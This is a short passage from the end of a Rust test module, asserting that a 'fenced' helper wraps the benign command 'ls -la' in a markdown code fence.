        assert_eq!(fenced("ls -la"), "```\nls -la\n```");
    }
}
